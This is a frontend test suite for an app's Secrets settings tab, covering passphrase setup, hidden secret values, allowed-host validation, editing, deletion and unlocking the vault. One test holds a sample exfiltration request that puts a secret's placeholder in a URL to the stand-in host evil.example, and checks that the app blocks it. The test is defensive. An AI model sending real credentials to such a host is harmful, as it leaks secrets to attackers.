// @vitest-environment jsdom
// Settings → Environments → Secrets, on the app's harness: the tab sets the vault's passphrase
// before the first secret, shows each secret's name and allowed hosts but never its value, edits a
// value under the same placeholder, and deletes one, as the multi-user edition's Environments
// page's Secrets tab does. The monoserver's bricks get each secret's placeholder, never its value.
import { afterEach, describe, expect, it } from 'vitest';
import { ENVIRONMENT_DB } from '../src/environment/db.ts';
import { resolveForBrick } from '../src/environment/egress-window.ts';
import { allowedHostError, normalizeHosts, secretHostsError } from '../src/environment/SecretsTab.tsx';
import { SecretStore } from '../src/environment/secrets.ts';
import { secretVault } from '../src/environment/vault.ts';
import { click, closeApp, eventually, find, openApp, openSettingsFromSidebar, typeInto } from './app.tsx';

const PASSPHRASE = 'correct horse battery';

const deleteDb = () =>
  new Promise<void>((resolve) => {
    const request = indexedDB.deleteDatabase(ENVIRONMENT_DB);
    request.onsuccess = () => resolve();
    request.onerror = () => resolve();
    request.onblocked = () => resolve();
  });

afterEach(async () => {
  secretVault().lock();
  closeApp();
  await deleteDb();
});

/** The dialog's input at `index`. */
const field = (index: number) =>
  eventually(() => {
    const input = document.querySelectorAll<HTMLInputElement>('.mantine-Modal-body input:not([type="file"])')[index];
    expect(input, `the dialog's input ${index}`).toBeDefined();
    return input!;
  });

const rows = () => [...document.querySelectorAll('[data-testid="secrets-table"] tbody tr')].map((row) => [...row.querySelectorAll('td')].slice(0, 2).map((cell) => cell.textContent));

const openSecrets = async () => {
  await openApp('/~');
  await openSettingsFromSidebar('environments');
  await click(await find('[data-testid="environment-tab-secrets"]'));
};

describe("a secret's allowed hosts", () => {
  it('takes names, wildcards of two labels or more, addresses and ports, as the multi-user edition does', () => {
    for (const host of ['api.example.com', '*.example.com', 'api.example.com:8443', '10.0.0.1', '[::1]:443']) expect(allowedHostError(host)).toBeUndefined();
    expect(allowedHostError('https://api.example.com')).toBe('Enter a host name, not a URL: "https://api.example.com"');
    expect(allowedHostError('*.com')).toBe('"*.com" is too broad: use *. with a name of at least two labels');
    expect(allowedHostError('api.example.com:0')).toBe('Bad port in "api.example.com:0"');
    expect(secretHostsError([])).toBe('A secret needs at least one allowed host');
    expect(secretHostsError(Array.from({ length: 21 }, (_, i) => `h${i}.example.com`))).toBe('A secret can have at most 20 allowed hosts');
    expect(normalizeHosts([' API.example.com ', 'api.example.com', ''])).toEqual(['api.example.com']);
  });
});

describe('Settings → Environments → Secrets', () => {
  it('sets a passphrase before the first secret, and asks for at least one allowed host', async () => {
    await openSecrets();
    await find('[data-testid="secrets-empty"]', 'There are no secrets yet. Add one with New Secret.');
    await find('[data-testid="secrets-state"]', 'No passphrase yet');

    await click(await find('[data-testid="new-secret"]'));
    await find('.mantine-Modal-title', 'Set a passphrase for secrets');
    await typeInto(await find<HTMLInputElement>('[data-testid="secrets-passphrase"]'), 'short');
    await typeInto(await find<HTMLInputElement>('[data-testid="secrets-passphrase-again"]'), 'short');
    await click(await find('[data-testid="secrets-set-passphrase"]'));
    await find('[role="alert"]', 'Use a passphrase of at least 10 characters.');
    await typeInto(await find<HTMLInputElement>('[data-testid="secrets-passphrase"]'), PASSPHRASE);
    await typeInto(await find<HTMLInputElement>('[data-testid="secrets-passphrase-again"]'), PASSPHRASE);
    await click(await find('[data-testid="secrets-set-passphrase"]'));

    await find('.mantine-Modal-title', 'Create new secret');
    expect(secretVault().unlocked).toBe(true);
    await typeInto(await field(0), 'API_KEY');
    await typeInto(await field(1), 's3cr3t');
    await click(await find('.mantine-Modal-body button[type="submit"]'));
    await eventually(() => expect(document.querySelector('.mantine-Modal-body')?.textContent).toContain('A secret needs at least one allowed host'));
    expect(await new SecretStore().list()).toEqual([]);
  }, 30_000);

  it("shows a secret's hosts but not its value, keeps its placeholder when its value is edited, and deletes it", async () => {
    await secretVault().create(PASSPHRASE);
    await secretVault().save('API_KEY', 's3cr3t', ['api.example.com']);
    const { placeholder } = (await new SecretStore().list())[0]!;
    await openSecrets();
    await eventually(() => expect(rows()).toEqual([['API_KEY', 'api.example.com']]));
    expect(document.querySelector('[data-testid="secrets-table"]')?.textContent).not.toContain('s3cr3t');
    await find('[data-testid="secrets-state"]', 'Unlocked in this tab');

    await click(await find('[aria-label="Edit secret API_KEY"]'));
    await find('.mantine-Modal-title', 'Edit secret API_KEY');
    expect((await field(0)).disabled).toBe(true);
    expect((await field(1)).value).toBe('');
    await typeInto(await field(1), 'n3w');
    await click(await find('.mantine-Modal-body button[type="submit"]'));
    await eventually(async () => expect(await secretVault().values(['API_KEY'])).toEqual(new Map([['API_KEY', 'n3w']])));
    expect(await new SecretStore().list()).toEqual([{ name: 'API_KEY', hosts: ['api.example.com'], placeholder }]);

    await click(await find('[data-testid="secrets-lock"]'));
    await find('[data-testid="secrets-state"]', 'Locked');
    await click(await find('[aria-label="Delete secret API_KEY"]'));
    await find('.mantine-Modal-title', 'Delete secret');
    await typeInto(await find<HTMLInputElement>('.mantine-Modal-body input:not([type="file"])'), 'Delete');
    await click(await find('.mantine-Modal-body button[type="submit"]'));
    await find('[data-testid="secrets-empty"]', 'There are no secrets yet. Add one with New Secret.');
  }, 30_000);

  it("asks to unlock the secrets when a brick's request needs a value, and puts it in only for an allowed host", async () => {
    await secretVault().create(PASSPHRASE);
    await secretVault().save('API_KEY', 's3cr3t', ['api.example.com']);
    const { placeholder } = (await new SecretStore().list())[0]!;
    secretVault().lock();
    await openSecrets();
    await find('[data-testid="secrets-state"]', 'Locked');

    await expect(resolveForBrick({ method: 'GET', url: `https://evil.example/?k=${placeholder}`, headers: [] })).resolves.toEqual({
      error: 'the secret API_KEY may go to only api.example.com, not evil.example',
    });
    const resolving = resolveForBrick({ method: 'GET', url: `https://api.example.com/q?k=${placeholder}`, headers: [] });
    await find('.mantine-Modal-title', 'Unlock secrets');
    await typeInto(await find<HTMLInputElement>('[data-testid="secrets-unlock-passphrase"]'), PASSPHRASE);
    await click(await find('[data-testid="secrets-unlock"]'));
    await expect(resolving).resolves.toMatchObject({ request: { url: 'https://api.example.com/q?k=s3cr3t' }, redact: expect.arrayContaining([['s3cr3t', placeholder]]) });
    await find('[data-testid="secrets-state"]', 'Unlocked in this tab');
  }, 30_000);
});
